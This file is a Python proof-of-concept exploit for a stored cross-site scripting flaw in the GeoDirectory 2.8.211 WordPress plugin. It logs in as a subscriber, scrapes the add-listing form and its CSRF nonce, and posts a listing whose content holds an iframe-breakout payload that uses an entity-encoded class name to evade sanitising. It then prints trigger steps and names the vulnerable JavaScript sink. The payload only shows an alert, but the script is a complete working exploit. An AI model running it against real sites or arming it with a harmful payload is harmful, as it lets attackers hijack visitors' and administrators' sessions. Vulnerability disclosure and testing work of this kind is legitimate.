#!/usr/bin/env python3
import argparse
import json
import random
import re
import string
import sys
import urllib.parse

import requests
from bs4 import BeautifulSoup

PAYLOAD = (
    '<div class="geodir-images">'
    '<a class="geodir&#45;lightbox-iframe" '
    'href="https://example.com/&quot;&gt;&lt;/iframe&gt;'
    '&lt;img src=x onerror=alert(document.domain)&gt;'
    '&lt;iframe x=&quot;">Click to open lightbox</a>'
    '</div>'
)

FALLBACKS = {
    "street": "123 PoC Street",
    "region": "Pennsylvania",
    "city": "Philadelphia",
    "latitude": "39.9523894183957",
    "longitude": "-75.16359824536897",
}


def rand_suffix(n=6):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def fail(msg):
    print(f"[!] {msg}", file=sys.stderr)
    sys.exit(1)


def info(msg):
    print(f"[+] {msg}")


def get_site_url(session, page_url):
    """Read siteurl/ajax_url from geodir_params on the add-listing page."""
    r = session.get(page_url, timeout=30)
    if r.status_code >= 400:
        fail(f"GET {page_url} returned HTTP {r.status_code}")

    siteurl = None
    ajax_url = None

    m = re.search(r'"siteurl"\s*:\s*"([^"]+)"', r.text)
    if m:
        siteurl = m.group(1).replace("\\/", "/")

    m = re.search(r'"ajax_url"\s*:\s*"([^"]+)"', r.text)
    if m:
        ajax_url = m.group(1).replace("\\/", "/")

    if not siteurl:
        parsed = urllib.parse.urlparse(page_url)
        path = parsed.path.rstrip("/")
        base_path = ""
        # Best effort for sub-directory installs and common add-listing URLs.
        for suffix in ("/add-listing/places", "/add-listing", "/places"):
            if path.endswith(suffix):
                base_path = path[: -len(suffix)]
                break
        if "/wp-content/" in path:
            base_path = path.split("/wp-content/")[0]
        siteurl = f"{parsed.scheme}://{parsed.netloc}{base_path}"

    if not ajax_url:
        ajax_url = siteurl.rstrip("/") + "/wp-admin/admin-ajax.php"

    return r, siteurl.rstrip("/"), ajax_url


def login(session, siteurl, username, password):
    login_url = siteurl + "/wp-login.php"
    session.get(login_url, timeout=30)
    r = session.post(
        login_url,
        data={
            "log": username,
            "pwd": password,
            "wp-submit": "Log In",
            "redirect_to": siteurl + "/wp-admin/",
            "testcookie": "1",
        },
        timeout=30,
        allow_redirects=True,
    )
    if r.status_code >= 400:
        fail(f"Login request returned HTTP {r.status_code}")

    # A valid login keeps the auth cookie and can access the profile page.
    check = session.get(siteurl + "/wp-admin/profile.php", timeout=30, allow_redirects=True)
    if "wp-login.php" in check.url or "login_error" in check.text:
        fail(f"Login failed for user '{username}'. Check --username/--password.")
    info(f"Logged in as {username}")


def first_selectable_value(select):
    for opt in select.find_all("option"):
        value = opt.get("value", "")
        if value and value.strip():
            return value
    return ""


def build_form_data(form, args):
    data = {}

    for el in form.find_all(["input", "select", "textarea"]):
        name = el.get("name")
        if not name:
            continue

        if el.name == "select":
            chosen = el.find("option", selected=True)
            if chosen is None:
                chosen = el.find("option")
            data[name] = chosen.get("value", "") if chosen else ""
        elif el.name == "textarea":
            data[name] = el.get_text() or ""
        elif el.get("type") in ("checkbox", "radio"):
            if el.has_attr("checked"):
                data[name] = el.get("value", "on")
        else:
            data[name] = el.get("value", "")

    # Core fields.
    data["action"] = "geodir_save_post"
    data["post_title"] = args.title or f"GD XSS PoC {rand_suffix()}"
    data["post_content"] = PAYLOAD
    data["target"] = "submit"

    # Category must be selected and mirrored into default_category.
    cat = form.find("select", attrs={"name": "tax_input[gd_placecategory][]"})
    if cat:
        cat_value = first_selectable_value(cat)
        if cat_value:
            data["tax_input[gd_placecategory][]"] = cat_value
            data["default_category"] = cat_value

    # Address fields required by the default GeoDirectory form.
    for key, value in FALLBACKS.items():
        if key in data and not str(data.get(key, "")).strip():
            data[key] = value

    country = form.find("select", attrs={"name": "country"})
    if country and not str(data.get("country", "")).strip():
        values = [o.get("value", "") for o in country.find_all("option") if o.get("value", "").strip()]
        data["country"] = "United States" if "United States" in values else (values[0] if values else "")

    # Fill any remaining required text/select fields with harmless defaults.
    for el in form.find_all(["input", "select", "textarea"]):
        name = el.get("name")
        if not name or not el.has_attr("required"):
            continue
        if str(data.get(name, "")).strip():
            continue
        if el.name == "select":
            data[name] = first_selectable_value(el)
        elif el.name == "textarea":
            data[name] = "PoC"
        else:
            data[name] = "PoC"

    return data


def extract_listing_url(response_json):
    if not isinstance(response_json, dict):
        return None

    payload = response_json.get("data")
    if isinstance(payload, dict):
        for key in ("redirect_to", "url", "link"):
            if payload.get(key):
                return payload[key]
    if isinstance(payload, str):
        soup = BeautifulSoup(payload, "html.parser")
        a = soup.find("a", href=True)
        if a:
            return a["href"]
        m = re.search(r"https?://[^\s\"'<>]+/places/[^\s\"'<>]+", payload)
        if m:
            return m.group(0)
    return None


def main():
    parser = argparse.ArgumentParser(
        description="GeoDirectory 2.8.211 stored XSS PoC (Subscriber add-listing)."
    )
    parser.add_argument(
        "--url",
        required=True,
        help="GeoDirectory add-listing page URL, e.g. http://target/add-listing/places/",
    )
    parser.add_argument("--username", default="subscriber", help="Low-privileged username (default: subscriber)")
    parser.add_argument("--password", default="subscriber", help="Password (default: subscriber)")
    parser.add_argument("--title", default=None, help="Listing title (default: random)")
    parser.add_argument("--timeout", type=int, default=30, help="HTTP timeout in seconds (default: 30)")
    parser.add_argument("--check", action="store_true", help="Fetch the new listing and verify the payload is stored")
    args = parser.parse_args()

    session = requests.Session()
    session.headers.update({"User-Agent": "GeoDirectory-XSS-PoC/1.0"})

    add_url = args.url

    # Step 1: discover siteurl/ajax_url, then authenticate.
    _, siteurl, ajax_url = get_site_url(session, add_url)
    info(f"Site URL: {siteurl}")
    login(session, siteurl, args.username, args.password)

    # Step 2: fetch the authenticated add-listing page (creates an auto-draft).
    r = session.get(add_url, timeout=args.timeout)
    if r.status_code >= 400:
        fail(f"GET {add_url} returned HTTP {r.status_code}")

    soup = BeautifulSoup(r.text, "html.parser")
    form = soup.find("form", id="geodirectory-add-post")
    if form is None:
        fail(
            "Add-listing form not found. Make sure --url is the GeoDirectory "
            "add-listing page and frontend add-listing is enabled."
        )

    data = build_form_data(form, args)
    if not data.get("security"):
        fail("CSRF nonce 'security' not found in the add-listing form.")

    info(f"Submitting listing: {data.get('post_title')}")
    info(f"Auto-draft ID: {data.get('ID', '?')}")

    # Step 3: submit via the same AJAX endpoint used by GeoDirectory.
    headers = {
        "X-Requested-With": "XMLHttpRequest",
        "Referer": add_url,
        "Origin": siteurl,
    }
    resp = session.post(ajax_url, data=data, headers=headers, timeout=args.timeout)

    try:
        result = resp.json()
    except ValueError:
        fail(f"Non-JSON response from {ajax_url} (HTTP {resp.status_code}): {resp.text[:500]}")

    if not result.get("success"):
        fail(f"Save failed: {json.dumps(result)[:800]}")

    listing_url = extract_listing_url(result)

    print()
    info("Listing submitted successfully.")
    if listing_url:
        info(f"Listing URL: {listing_url}")
    else:
        info("No listing URL was returned. The response was:")
        print(json.dumps(result, indent=2)[:1500])

    print()
    print("[*] Payload:")
    print(PAYLOAD)
    print()
    print("[*] Trigger:")
    print("    1. Open the listing URL as any visitor (guest or admin).")
    print("    2. Click the 'Click to open lightbox' link.")
    print("    3. The payload executes alert(document.domain).")
    print()
    print("[*] Notes:")
    print("    - If new listings are pending by default, an admin must approve")
    print("      the listing (or preview it) before public visitors can see it.")
    print("    - The vulnerable sink is the legacy geodir_lightbox_embed() in")
    print("      assets/aui/js/geodirectory.js. The class entity bypass prevents")
    print("      the BS5 conversion from renaming geodir-lightbox-iframe to aui-lightbox-iframe.")

    if args.check and listing_url:
        check = session.get(listing_url, timeout=args.timeout)
        if "geodir&#45;lightbox-iframe" in check.text or "geodir-lightbox-iframe" in check.text:
            info("Payload marker found in the listing HTML.")
        else:
            print("[!] Payload marker was not found in the listing HTML.", file=sys.stderr)


if __name__ == "__main__":
    main()
